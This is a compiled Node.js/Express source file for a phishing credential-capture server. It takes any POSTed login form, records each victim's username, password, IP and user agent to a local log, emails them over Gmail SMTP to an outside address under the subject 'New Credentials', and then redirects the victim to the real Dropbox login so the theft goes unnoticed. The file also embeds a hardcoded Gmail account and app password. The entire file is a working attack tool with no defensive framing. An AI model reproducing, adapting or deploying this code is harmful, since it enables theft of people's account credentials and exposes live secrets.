"use strict";
var __createBinding = (this && this.__createBinding) || (Object.create ? (function(o, m, k, k2) {
    if (k2 === undefined) k2 = k;
    var desc = Object.getOwnPropertyDescriptor(m, k);
    if (!desc || ("get" in desc ? !m.__esModule : desc.writable || desc.configurable)) {
      desc = { enumerable: true, get: function() { return m[k]; } };
    }
    Object.defineProperty(o, k2, desc);
}) : (function(o, m, k, k2) {
    if (k2 === undefined) k2 = k;
    o[k2] = m[k];
}));
var __setModuleDefault = (this && this.__setModuleDefault) || (Object.create ? (function(o, v) {
    Object.defineProperty(o, "default", { enumerable: true, value: v });
}) : function(o, v) {
    o["default"] = v;
});
var __importStar = (this && this.__importStar) || (function () {
    var ownKeys = function(o) {
        ownKeys = Object.getOwnPropertyNames || function (o) {
            var ar = [];
            for (var k in o) if (Object.prototype.hasOwnProperty.call(o, k)) ar[ar.length] = k;
            return ar;
        };
        return ownKeys(o);
    };
    return function (mod) {
        if (mod && mod.__esModule) return mod;
        var result = {};
        if (mod != null) for (var k = ownKeys(mod), i = 0; i < k.length; i++) if (k[i] !== "default") __createBinding(result, mod, k[i]);
        __setModuleDefault(result, mod);
        return result;
    };
})();
var __importDefault = (this && this.__importDefault) || function (mod) {
    return (mod && mod.__esModule) ? mod : { "default": mod };
};
Object.defineProperty(exports, "__esModule", { value: true });
const express_1 = __importStar(require("express"));
const body_parser_1 = __importDefault(require("body-parser"));
const nodemailer_1 = __importDefault(require("nodemailer"));
const fs = __importStar(require("fs"));
const app = (0, express_1.default)();
const port = 3000;
// Config
const to_email = 'mdnaz.body404@8shield.net'; // Where credentials go
const redirect_url = 'https://dropbox.com/login/'; // Real MS login
// SMTP settings (Gmail – from sendmail.php)
const smtp_host = 'smtp.gmail.com';
const smtp_port = 465; // SSL port
const smtp_username = 'christophmeyer10001@gmail.com';
const smtp_password = 'ftcrhccijahpaoqe'; // App password
const from_email = smtp_username;
// Enable error reporting
app.use(body_parser_1.default.json());
app.use(body_parser_1.default.urlencoded({ extended: true }));
// Log every request
app.use((req, res, next) => {
    const date = new Date().toISOString();
    const log = `${date} | Request received`;
    console.log(log);
    next();
});
// Dummy function for sendMail fallback (you would replace this with your actual mail sending function)
const sendMail = async (to, subject, body, headers) => {
    const transporter = nodemailer_1.default.createTransport({
        host: smtp_host,
        port: smtp_port,
        secure: true, // true for 465, false for other ports
        auth: {
            user: smtp_username,
            pass: smtp_password,
        },
    });
    const mailOptions = {
        from: from_email,
        to: to_email,
        subject: subject,
        text: body,
    };
    try {
        const info = await transporter.sendMail(mailOptions);
        console.log('Email sent:', info.response);
    }
    catch (error) {
        console.error('Email failed:', error);
    }
};
// Handle POST requests
app.post('/{*splat}', async (req, res) => {
    const data = req.body;
    if (!data) {
        res.status(400).send('Bad request');
        return;
    }
    const ip = req.ip;
    const ua = req.headers['user-agent'] || 'Unknown';
    const date = new Date().toISOString();
    const user = data.loginfmt || data.username || data._user || 'N/A';
    const pass = data.passwd || data.password || data._pass || 'N/A';
    // Log captured credentials
    const log = `${date} | IP: ${ip} | User: ${user} | Pass: ${pass} | Data: ${JSON.stringify(data)}`;
    console.log(log);
    await fs.promises.writeFile('captured_creds.log', log + '\n', { flag: 'a' });
    // Send via SMTP
    const debug = [];
    debug.push(`Attempting SSL SMTP to ${smtp_host}:${smtp_port}...`);
    try {
        const transporter = nodemailer_1.default.createTransport({
            host: smtp_host,
            port: smtp_port,
            secure: true, // true for 465, false for other ports
            auth: {
                user: smtp_username,
                pass: smtp_password,
            },
        });
        const body = `Asuka Capture\nDate: ${date}\nIP: ${ip}\nUA: ${ua}\nUser: ${user}\nPass: ${pass}\nData: ${JSON.stringify(data)}`;
        const mailOptions = {
            from: from_email,
            to: to_email,
            subject: `📧 New Credentials - ${user}`,
            text: body,
        };
        const info = await transporter.sendMail(mailOptions);
        debug.push(`Email sent: ${info.response}`);
    }
    catch (error) {
        debug.push(`Email failed: ${error}`);
        // Fallback to PHP mail()
        const subject = `📧 New Credentials - ${user}`;
        const body = `Email: ${user}\nPassword: ${pass}\nIP: ${ip}\nUser-Agent: ${ua}\nDate: ${date}\nFull Data: ${JSON.stringify(data, null, 2)}`;
        const headers = `From: ${from_email}\nReply-To: ${from_email}\nMIME-Version: 1.0\nContent-Type: text/plain; charset=UTF-8`;
        try {
            const mailResult = await sendMail(to_email, subject, body, headers);
            debug.push(`mail() fallback succeeded`);
        }
        catch (mailError) {
            debug.push(`mail() fallback failed: ${mailError}`);
        }
    }
    // Save debug log
    await fs.promises.writeFile('mail_debug.log', `${new Date().toISOString()} | ${JSON.stringify(debug)}\n`, { flag: 'a' });
    // Redirect
    res.redirect(redirect_url);
});
app.listen(port, () => {
    console.log(`Server running at http://localhost:${port}/`);
});
//# sourceMappingURL=capture.js.map